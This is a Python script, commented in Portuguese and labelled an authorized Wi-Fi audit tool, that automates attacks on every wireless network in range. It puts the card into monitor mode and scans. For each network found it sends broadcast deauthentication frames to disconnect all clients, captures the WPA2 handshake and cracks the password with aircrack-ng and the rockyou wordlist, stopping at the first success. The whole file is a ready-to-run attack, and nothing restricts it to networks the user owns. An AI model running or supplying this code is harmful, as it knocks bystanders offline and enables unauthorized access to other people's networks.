#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Ferramenta de auditoria Wi-Fi para testes de segurança autorizados.
Requer Linux, privilégios root e as bibliotecas scapy e aircrack-ng instaladas.
Este script varre redes, captura handshakes e tenta quebrar a senha com dicionário,
prosseguindo para a próxima rede se não conseguir.
"""

import os
import sys
import time
import subprocess
import threading
from scapy.all import *

# Configurações
# Tenta pegar a interface via argumento ou usa padrão
INTERFACE = sys.argv[1] if len(sys.argv) > 1 else "wlp63s0"

# Caminho para o dicionário (tenta local primeiro)
# Se não encontrar no diretório atual, avisa o usuário
DICTIONARY_FILE = "rockyou.txt" 
CAPTURE_TIMEOUT = 30                # Tempo máximo para capturar handshake (segundos)
DEAUTH_COUNT = 25                   # Número de pacotes deauth a enviar
CLIENT_MAC = "ff:ff:ff:ff:ff:ff"    # Broadcast para atacar todos os clientes

def enable_monitor_mode(iface):
    """Ativa o modo monitor na interface usando airmon-ng."""
    print(f"[*] Ativando modo monitor em {iface}...")
    os.system(f"sudo airmon-ng start {iface}")
    # Descobre a interface monitor
    result = subprocess.check_output(
        "iwconfig 2>/dev/null | grep 'Mode:Monitor' | awk '{print $1}'",
        shell=True, text=True
    ).strip()
    if result:
        mon_iface = result
        print(f"[+] Modo monitor ativado em {mon_iface}")
        return mon_iface
    else:
        print("[!] Falha ao ativar modo monitor.")
        sys.exit(1)

def scan_networks(iface):
    """Escaneia redes Wi-Fi e retorna uma lista de dicionários com BSSID, ESSID e canal."""
    print("[*] Escaneando redes... (pressione Ctrl+C para interromper)")
    networks = []
    def packet_handler(pkt):
        if pkt.haslayer(Dot11Beacon):
            bssid = pkt.addr2
            essid = pkt.info.decode('utf-8', errors='ignore') if pkt.info else "<Hidden>"
            stats = pkt[Dot11Beacon].network_stats()
            channel = stats.get("channel")
            # Evita duplicatas
            if not any(net['bssid'] == bssid for net in networks):
                networks.append({"bssid": bssid, "essid": essid, "channel": channel})
                print(f"BSSID: {bssid} | ESSID: {essid} | Canal: {channel}")
    try:
        sniff(iface=iface, prn=packet_handler, store=0)
    except KeyboardInterrupt:
        print("\n[*] Escaneamento interrompido.")
    return networks

def set_channel(iface, channel):
    """Altera o canal da interface monitor."""
    os.system(f"sudo iwconfig {iface} channel {channel}")

def deauth_attack(iface, target_bssid, client_mac="ff:ff:ff:ff:ff:ff", count=20):
    """Envia pacotes de desautenticação para forçar clientes a se reconectarem."""
    print(f"[*] Iniciando ataque de desautenticação contra {target_bssid}...")
    dot11 = Dot11(addr1=client_mac, addr2=target_bssid, addr3=target_bssid)
    packet = RadioTap() / dot11 / Dot11Deauth()
    for i in range(count):
        sendp(packet, iface=iface, count=1, inter=0.1, verbose=0)
        time.sleep(0.1)
    print("[+] Ataque de deauth concluído.")

def capture_handshake(iface, target_bssid, channel, output_file="handshake.cap", timeout=30):
    """Captura o handshake WPA2 em um arquivo .cap."""
    set_channel(iface, channel)
    print(f"[*] Capturando handshake em {target_bssid} (canal {channel}) por {timeout} segundos...")
    def filter_eapol(pkt):
        return pkt.haslayer(EAPOL) and pkt.addr2 == target_bssid
    packets = sniff(iface=iface, lfilter=filter_eapol, timeout=timeout)
    if packets:
        wrpcap(output_file, packets)
        print(f"[+] Handshake capturado e salvo em {output_file}")
        return True
    else:
        print("[!] Nenhum handshake capturado.")
        return False

def crack_handshake(handshake_file, bssid, dictionary_file):
    """Tenta quebrar a senha com aircrack-ng. Retorna True se bem-sucedido."""
    print(f"[*] Iniciando cracking com dicionário {dictionary_file}...")
    # Executa aircrack-ng e captura a saída
    cmd = f"aircrack-ng -w {dictionary_file} -b {bssid} {handshake_file}"
    process = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
    stdout, stderr = process.communicate()
    
    # Verifica se a senha foi encontrada (aircrack-ng retorna 0 e exibe "KEY FOUND!")
    if "KEY FOUND!" in stdout:
        print("\n[+] Senha encontrada!")
        # Extrai a senha da saída
        for line in stdout.split('\n'):
            if "KEY FOUND!" in line:
                print(f"[+] {line.strip()}")
                break
        return True
    else:
        print("[!] Senha não encontrada no dicionário.")
        return False

def main():
    # Verifica se é root
    if os.geteuid() != 0:
        print("[!] Este script precisa ser executado como root.")
        sys.exit(1)
    
    # Verifica se o dicionário existe
    if not os.path.isfile(DICTIONARY_FILE):
        print(f"[!] Arquivo de dicionário não encontrado: {DICTIONARY_FILE}")
        print(f"[*] Certifique-se de que 'rockyou.txt' está no mesmo diretório ou edite o script.")
        print(f"[*] Uso: sudo python3 {sys.argv[0]} [interface]")
        sys.exit(1)

    # Ativa modo monitor
    mon_iface = enable_monitor_mode(INTERFACE)

    # Escaneia redes
    networks = scan_networks(mon_iface)
    if not networks:
        print("[!] Nenhuma rede encontrada.")
        os.system(f"sudo airmon-ng stop {mon_iface}")
        sys.exit(0)

    print(f"\n[*] Encontradas {len(networks)} redes. Iniciando ataques em sequência...\n")

    # Itera sobre as redes encontradas
    for idx, net in enumerate(networks):
        bssid = net['bssid']
        essid = net['essid']
        channel = net['channel']
        # Exibe progresso no formato [atual/total]
        print(f"[{idx+1}/{len(networks)}] Tentando rede: {essid} ({bssid}) no canal {channel}")

        # Nome do arquivo de handshake temporário
        handshake_file = f"handshake_{bssid.replace(':', '')}.cap"

        # Inicia a captura em thread separada
        capture_thread = threading.Thread(
            target=capture_handshake,
            args=(mon_iface, bssid, channel, handshake_file, CAPTURE_TIMEOUT)
        )
        capture_thread.start()

        # Pequena pausa antes do deauth
        time.sleep(2)

        # Executa ataque de desautenticação
        deauth_attack(mon_iface, bssid, CLIENT_MAC, count=DEAUTH_COUNT)

        # Aguarda o fim da captura
        capture_thread.join()

        # Se handshake foi capturado, tenta quebrar a senha
        if os.path.isfile(handshake_file) and os.path.getsize(handshake_file) > 0:
            if crack_handshake(handshake_file, bssid, DICTIONARY_FILE):
                print(f"\n[+] Sucesso! A senha da rede {essid} foi encontrada.")
                # Remove arquivo temporário
                os.remove(handshake_file)
                break
            else:
                print(f"[-] Não foi possível quebrar a senha para {essid}. Passando para a próxima.\n")
                os.remove(handshake_file)  # Limpa arquivo
        else:
            print(f"[-] Falha na captura de handshake para {essid}. Passando para a próxima.\n")

    else:
        print("[!] Nenhuma senha foi encontrada em todas as redes.")

    # Desativa modo monitor
    os.system(f"sudo airmon-ng stop {mon_iface}")
    print("[*] Modo monitor desativado. Script encerrado.")

if __name__ == "__main__":
    main()